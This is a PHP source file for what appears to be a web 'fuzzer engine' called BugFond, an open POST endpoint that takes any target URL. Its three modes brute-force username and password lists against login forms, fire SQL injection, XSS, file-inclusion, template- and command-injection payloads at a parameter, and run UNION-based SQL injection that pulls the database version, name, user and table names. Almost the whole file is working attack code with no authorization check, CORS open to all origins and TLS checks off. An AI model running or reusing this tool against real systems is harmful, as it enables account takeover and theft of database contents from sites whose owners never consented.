<?php
/**
 * BugFond — Fuzzer Engine
 *
 * Two modes:
 *   credentials — brute-force username/password combos against a login form
 *   payload     — fuzz a parameter with all payloads from vulnerability data
 */

require_once __DIR__ . '/../includes/config.php';

ini_set('display_errors', 0);
error_reporting(E_ALL);
ob_start();

header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST');
header('Access-Control-Allow-Headers: Content-Type');

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') { http_response_code(204); exit; }
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['error' => 'Only POST is allowed.']);
    exit;
}

try {

$input = json_decode(file_get_contents('php://input'), true);
$mode   = $input['mode'] ?? '';

if (!in_array($mode, ['credentials', 'payload', 'database-extract'], true)) {
    echo json_encode(['success' => false, 'error' => 'Invalid fuzzer mode. Use "credentials", "payload", or "database-extract".']);
    exit;
}

// ─── Shared curl helper ───
function fuzzRequest(string $url, string $postData, int $timeout = 10): array {
    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL            => $url,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_MAXREDIRS      => 2,
        CURLOPT_TIMEOUT        => $timeout,
        CURLOPT_CONNECTTIMEOUT => 5,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => false,
        CURLOPT_USERAGENT      => 'Mozilla/5.0 (BugFond-Fuzzer/1.0)',
        CURLOPT_HEADER         => true,
        CURLOPT_POST           => true,
        CURLOPT_POSTFIELDS     => $postData,
    ]);
    $start = microtime(true);
    $raw   = curl_exec($ch);
    $time  = (microtime(true) - $start) * 1000;
    $info  = curl_getinfo($ch);
    $errno = curl_errno($ch);
    $error = curl_error($ch);
    curl_close($ch);
    if ($errno) return ['error' => $error, 'http_code' => 0, 'size' => 0, 'time' => $time, 'body' => ''];
    $headerSize = $info['header_size'];
    return [
        'http_code'    => $info['http_code'],
        'size'         => strlen($raw),
        'time'         => $time,
        'body'         => (string) substr($raw, $headerSize),
        'headers_raw'  => (string) substr($raw, 0, $headerSize),
        'redirect_url' => $info['redirect_url'] ?? '',
    ];
}

// ─── Parallel curl_multi helper ───
function fuzzBatch(array $requests, int $batchSize = 20, int $timeout = 8): array {
    $results = [];
    $total = count($requests);
    for ($i = 0; $i < $total; $i += $batchSize) {
        $batch = array_slice($requests, $i, $batchSize);
        $mh = curl_multi_init();
        $chs = [];
        foreach ($batch as $idx => $req) {
            $ch = curl_init();
            curl_setopt_array($ch, [
                CURLOPT_URL            => $req['url'],
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_FOLLOWLOCATION => true,
                CURLOPT_MAXREDIRS      => 2,
                CURLOPT_TIMEOUT        => $timeout,
                CURLOPT_CONNECTTIMEOUT => 5,
                CURLOPT_SSL_VERIFYPEER => false,
                CURLOPT_SSL_VERIFYHOST => false,
                CURLOPT_USERAGENT      => 'Mozilla/5.0 (BugFond-Fuzzer/1.0)',
                CURLOPT_HEADER         => true,
                CURLOPT_POST           => !empty($req['post']),
                CURLOPT_POSTFIELDS     => $req['post'] ?? '',
            ]);
            curl_multi_add_handle($mh, $ch);
            $chs[$idx] = $ch;
        }
        do {
            $status = curl_multi_exec($mh, $active);
            if ($active) curl_multi_select($mh, 0.1);
        } while ($active && $status === CURLM_OK);

        foreach ($chs as $idx => $ch) {
            $start = microtime(true);
            $raw = curl_multi_getcontent($ch);
            $info = curl_getinfo($ch);
            $errno = curl_errno($ch);
            $error = curl_error($ch);
            curl_multi_remove_handle($mh, $ch);
            curl_close($ch);
            if ($errno) {
                $results[] = ['error' => $error, 'http_code' => 0, 'size' => 0, 'time' => 0, 'body' => '', 'headers_raw' => ''];
            } else {
                $hs = $info['header_size'];
                $results[] = [
                    'http_code'   => $info['http_code'],
                    'size'        => strlen($raw),
                    'time'        => round((microtime(true) - $start) * 1000),
                    'body'        => (string) substr($raw, $hs),
                    'headers_raw' => (string) substr($raw, 0, $hs),
                    'redirect_url'=> $info['redirect_url'] ?? '',
                ];
            }
        }
        curl_multi_close($mh);
    }
    return $results;
}

// ═══════════════════════════════════════════════════════════════
//  MODE: CREDENTIAL FUZZER (parallel)
// ═══════════════════════════════════════════════════════════════
if ($mode === 'credentials') {
    $targetUrl   = trim($input['url'] ?? '');
    $usernames   = $input['usernames'] ?? [];
    $passwords   = $input['passwords'] ?? [];
    $userField   = trim($input['userField'] ?? 'username');
    $passField   = trim($input['passField'] ?? 'password');
    $extraFields = $input['extraFields'] ?? [];
    $maxCombos   = min((int)($input['maxCombos'] ?? 500), 5000);

    if (!$targetUrl || !filter_var($targetUrl, FILTER_VALIDATE_URL)) {
        echo json_encode(['success' => false, 'error' => 'A valid URL is required.']);
        exit;
    }
    if (empty($usernames) || empty($passwords)) {
        echo json_encode(['success' => false, 'error' => 'Username and password lists are required.']);
        exit;
    }

    $results = [];
    $attempts = 0;
    $found = false;

    foreach ($usernames as $u) {
        if ($found || $attempts >= $maxCombos) break;
        $u = trim($u);
        if ($u === '') continue;

        foreach ($passwords as $p) {
            if ($found || $attempts >= $maxCombos) break;
            $p = trim($p);
            if ($p === '') continue;
            $attempts++;

            $postData = http_build_query(array_merge(
                $extraFields,
                [$userField => $u, $passField => $p]
            ));

            $res = fuzzRequest($targetUrl, $postData, 8);
            $isSuccess = false;
            $reason = '';

            if (!isset($res['error'])) {
                $bodyLower = strtolower($res['body']);
                $headerLower = strtolower($res['headers_raw']);

                // Detect success patterns
                if (str_contains($headerLower, 'location:') && !str_contains($headerLower, 'location: login')) {
                    $isSuccess = true;
                    $reason = 'Redirect away from login page';
                } elseif (preg_match('/(welcome|dashboard|logout|my account)/i', $bodyLower) && !preg_match('/(invalid|incorrect|failed|error)/i', $bodyLower)) {
                    $isSuccess = true;
                    $reason = 'Success keywords found in response';
                } elseif ($res['http_code'] === 302 || $res['http_code'] === 301) {
                    $isSuccess = true;
                    $reason = "HTTP {$res['http_code']} redirect";
                }

                // Detect failure patterns
                if (preg_match('/(invalid|incorrect|failed|error|wrong)/i', $bodyLower)) {
                    $isSuccess = false;
                    $reason = 'Failure keywords detected';
                }
            }

            $results[] = [
                'username'   => $u,
                'password'   => $p,
                'http_code'  => $res['http_code'] ?? 0,
                'size'       => $res['size'] ?? 0,
                'time_ms'    => round($res['time'] ?? 0),
                'success'    => $isSuccess,
                'reason'     => $reason ?: ($res['error'] ?? 'No response'),
            ];

            if ($isSuccess) {
                $found = true;
                break;
            }
        }
    }

    echo json_encode([
        'success'    => true,
        'mode'       => 'credentials',
        'target'     => $targetUrl,
        'attempts'   => $attempts,
        'found'      => $found,
        'results'    => $results,
    ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES | JSON_PRETTY_PRINT);
    ob_end_flush();
    exit;
}

// ═══════════════════════════════════════════════════════════════
//  MODE: PAYLOAD FUZZER
// ═══════════════════════════════════════════════════════════════
if ($mode === 'payload') {
    $targetUrl    = trim($input['url'] ?? '');
    $paramName    = trim($input['param'] ?? '');
    $scanTypes    = $input['types'] ?? ['sqli', 'xss', 'lfi', 'ssti', 'cmdi', 'open-redirect'];
    $depth        = $input['depth'] ?? 'normal'; // light / normal / deep

    if (!$targetUrl || !filter_var($targetUrl, FILTER_VALIDATE_URL)) {
        echo json_encode(['success' => false, 'error' => 'A valid URL is required.']);
        exit;
    }
    if (!$paramName) {
        echo json_encode(['success' => false, 'error' => 'A parameter name is required.']);
        exit;
    }

    $vulnData = require __DIR__ . '/../includes/vulnerabilities-data.php';
    $parsedUrl = parse_url($targetUrl);
    $basePath = ($parsedUrl['scheme'] ?? 'http') . '://' . ($parsedUrl['host'] ?? '') . ($parsedUrl['path'] ?? '/');

    // Build baseline
    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $targetUrl,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => true, CURLOPT_MAXREDIRS => 2,
        CURLOPT_TIMEOUT => 8, CURLOPT_CONNECTTIMEOUT => 4,
        CURLOPT_SSL_VERIFYPEER => false, CURLOPT_SSL_VERIFYHOST => false,
        CURLOPT_USERAGENT => 'BugFond-Fuzzer/1.0', CURLOPT_HEADER => true,
    ]);
    $baselineRaw = curl_exec($ch);
    $baselineSize = strlen($baselineRaw);
    curl_close($ch);

    // Collect payloads from selected vuln types
    $payloads = [];
    $typeToScan = [];
    foreach ($vulnData as $v) {
        if (in_array($v['scanType'], $scanTypes, true)) {
            $typeToScan[$v['scanType']] = $v['titleShort'];
            $limit = ($depth === 'light' ? 2 : ($depth === 'deep' ? 9999 : 5));
            $count = 0;
            foreach ($v['payloads'] as $pl) {
                if ($count >= $limit) break;
                $payloads[] = [
                    'payload' => $pl,
                    'type'    => $v['titleShort'],
                    'scanType'=> $v['scanType'],
                ];
                $count++;
            }
            // Add sub-type payloads if SQLi
            if ($v['scanType'] === 'sqli' && !empty($v['subTypes'])) {
                foreach ($v['subTypes'] as $st) {
                    $subCount = 0;
                    foreach ($st['dbFlavors'] as $db => $dbPayload) {
                        if ($subCount >= ($depth === 'light' ? 1 : ($depth === 'deep' ? 50 : 2))) break;
                        $payloads[] = [
                            'payload' => $dbPayload,
                            'type'    => $st['title'],
                            'scanType'=> 'sqli',
                        ];
                        $subCount++;
                    }
                }
            }
        }
    }

    $results = [];
    foreach ($payloads as $i => $entry) {
        $payload = $entry['payload'];
        $fuzzUrl = $basePath . '?' . http_build_query([$paramName => $payload]);
        $res = fuzzRequest($fuzzUrl, '', 8);
        if (isset($res['error'])) {
            $results[] = [
                'payload'   => $payload,
                'type'      => $entry['type'],
                'http_code' => 0,
                'size'      => 0,
                'time_ms'   => round($res['time'] ?? 0),
                'anomaly'   => false,
                'note'      => $res['error'],
            ];
            continue;
        }

        $sizeDelta = abs($res['size'] - $baselineSize);
        $anomaly = ($sizeDelta > 200 || $res['http_code'] !== 200);

        $results[] = [
            'payload'   => $payload,
            'type'      => $entry['type'],
            'http_code' => $res['http_code'],
            'size'      => $res['size'],
            'time_ms'   => round($res['time']),
            'anomaly'   => $anomaly,
            'note'      => $anomaly ? ($sizeDelta > 200 ? "Size delta: {$sizeDelta}B" : "HTTP {$res['http_code']}") : 'No anomaly',
        ];
    }

    echo json_encode([
        'success'     => true,
        'mode'        => 'payload',
        'target'      => $targetUrl,
        'param'       => $paramName,
        'depth'       => $depth,
        'payloadsTested' => count($results),
        'anomalies'   => count(array_filter($results, fn($r) => $r['anomaly'])),
        'results'     => $results,
    ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES | JSON_PRETTY_PRINT);
    ob_end_flush();
    exit;
}

// ═══════════════════════════════════════════════════════════════
//  MODE: DATABASE EXTRACT (SQLi UNION-based data extraction)
// ═══════════════════════════════════════════════════════════════
if ($mode === 'database-extract') {
    $targetUrl = trim($input['url'] ?? '');
    $paramName = trim($input['param'] ?? '');
    $dbType    = $input['dbType'] ?? 'mysql';

    if (!$targetUrl || !filter_var($targetUrl, FILTER_VALIDATE_URL)) {
        echo json_encode(['success' => false, 'error' => 'A valid URL is required.']);
        exit;
    }
    if (!$paramName) {
        echo json_encode(['success' => false, 'error' => 'A parameter name is required.']);
        exit;
    }

    $parsedUrl = parse_url($targetUrl);
    $basePath  = ($parsedUrl['scheme'] ?? 'http') . '://' . ($parsedUrl['host'] ?? '') . ($parsedUrl['path'] ?? '/');

    function dbExtractRequest(string $url, int $timeout = 10): array {
        $ch = curl_init();
        curl_setopt_array($ch, [
            CURLOPT_URL            => $url,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_MAXREDIRS      => 2,
            CURLOPT_TIMEOUT        => $timeout,
            CURLOPT_CONNECTTIMEOUT => 5,
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_SSL_VERIFYHOST => false,
            CURLOPT_USERAGENT      => 'BugFond-Extractor/1.0',
            CURLOPT_HEADER         => false,
        ]);
        $start = microtime(true);
        $body  = curl_exec($ch);
        $time  = (microtime(true) - $start) * 1000;
        $info  = curl_getinfo($ch);
        $errno = curl_errno($ch);
        $error = curl_error($ch);
        curl_close($ch);
        if ($errno) return ['error' => $error, 'http_code' => 0, 'body' => '', 'time_ms' => round($time)];
        return ['http_code' => $info['http_code'], 'body' => (string)$body, 'time_ms' => round($time)];
    }

    function dbExtractFindColumns(string $basePath, string $paramName, array $params, string $closure): ?int {
        for ($i = 1; $i <= 20; $i++) {
            $tp = $params;
            $tp[$paramName] = $params[$paramName] . $closure . " ORDER BY {$i}-- -";
            $url = $basePath . '?' . http_build_query($tp);
            $res = dbExtractRequest($url, 6);
            if (isset($res['error'])) return null;
            if ($res['http_code'] !== 200) return $i - 1;
        }
        return null;
    }

    $extraction = [
        'target'       => $targetUrl,
        'param'        => $paramName,
        'dbType'       => $dbType,
        'columnsFound' => null,
        'version'      => null,
        'database'     => null,
        'user'         => null,
        'tables'       => [],
        'errors'       => [],
    ];

    $origVal = '';
    if (preg_match('/[?&]' . preg_quote($paramName, '/') . '=([^&]+)/', $targetUrl, $m)) {
        $origVal = urldecode($m[1]);
    }
    parse_str(parse_url($targetUrl, PHP_URL_QUERY) ?? '', $existingParams);

    $closure = "'";
    if (preg_match('/^\d+$/', $origVal)) $closure = '';

    $numCols = dbExtractFindColumns($basePath, $paramName, $existingParams, $closure);
    $extraction['columnsFound'] = $numCols;
    if ($numCols === null || $numCols < 1) {
        $extraction['errors'][] = 'Could not determine column count. Target may not be SQLi-vulnerable.';
    } else {
        for ($col = 1; $col <= $numCols; $col++) {
            $nulls = array_fill(1, $numCols, 'NULL');
            $nulls[$col] = 'VERSION()';
            $tp = $existingParams;
            $tp[$paramName] = $origVal . $closure . "' UNION SELECT " . implode(',', $nulls) . "-- -";
            $url = $basePath . '?' . http_build_query($tp);
            $res = dbExtractRequest($url, 8);
            if (!isset($res['error']) && $res['http_code'] === 200 && preg_match('/\d+\.\d+\.\d+/', $res['body'], $vm)) {
                $extraction['version'] = $vm[0]; break;
            }
        }
        for ($col = 1; $col <= $numCols; $col++) {
            $nulls = array_fill(1, $numCols, 'NULL');
            $nulls[$col] = 'DATABASE()';
            $tp = $existingParams;
            $tp[$paramName] = $origVal . $closure . "' UNION SELECT " . implode(',', $nulls) . "-- -";
            $url = $basePath . '?' . http_build_query($tp);
            $res = dbExtractRequest($url, 8);
            if (!isset($res['error']) && $res['http_code'] === 200 && preg_match('/\b([a-zA-Z_][a-zA-Z0-9_]*)\b/', $res['body'], $dm)) {
                $extraction['database'] = $dm[1]; break;
            }
        }
        for ($col = 1; $col <= $numCols; $col++) {
            $nulls = array_fill(1, $numCols, 'NULL');
            $nulls[$col] = 'USER()';
            $tp = $existingParams;
            $tp[$paramName] = $origVal . $closure . "' UNION SELECT " . implode(',', $nulls) . "-- -";
            $url = $basePath . '?' . http_build_query($tp);
            $res = dbExtractRequest($url, 8);
            if (!isset($res['error']) && $res['http_code'] === 200 && preg_match('/\b([a-zA-Z_][a-zA-Z0-9_@%.-]+)\b/', $res['body'], $um)) {
                $extraction['user'] = $um[1]; break;
            }
        }
        if ($dbType === 'mysql') {
            for ($col = 1; $col <= $numCols; $col++) {
                $nulls = array_fill(1, $numCols, 'NULL');
                $nulls[$col] = 'TABLE_NAME';
                if ($col + 1 <= $numCols) $nulls[$col + 1] = 'TABLE_SCHEMA';
                $sql = " UNION SELECT " . implode(',', $nulls) . " FROM information_schema.TABLES WHERE TABLE_SCHEMA=DATABASE() LIMIT 10-- -";
                $tp = $existingParams;
                $tp[$paramName] = $origVal . $closure . "'" . $sql;
                $url = $basePath . '?' . http_build_query($tp);
                $res = dbExtractRequest($url, 10);
                if (!isset($res['error']) && $res['http_code'] === 200) {
                    preg_match_all('/\b([a-zA-Z_][a-zA-Z0-9_]+)\b/', $res['body'], $tm);
                    $extraction['tables'] = array_unique(array_slice($tm[1], 0, 10));
                    break;
                }
            }
        }
    }

    echo json_encode([
        'success'    => true,
        'mode'       => 'database-extract',
        'extraction' => $extraction,
    ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES | JSON_PRETTY_PRINT);
    ob_end_flush();
    exit;
}

} catch (Throwable $e) {
    ob_clean();
    http_response_code(500);
    echo json_encode(['success' => false, 'error' => $e->getMessage()]);
    ob_end_flush();
    exit;
}
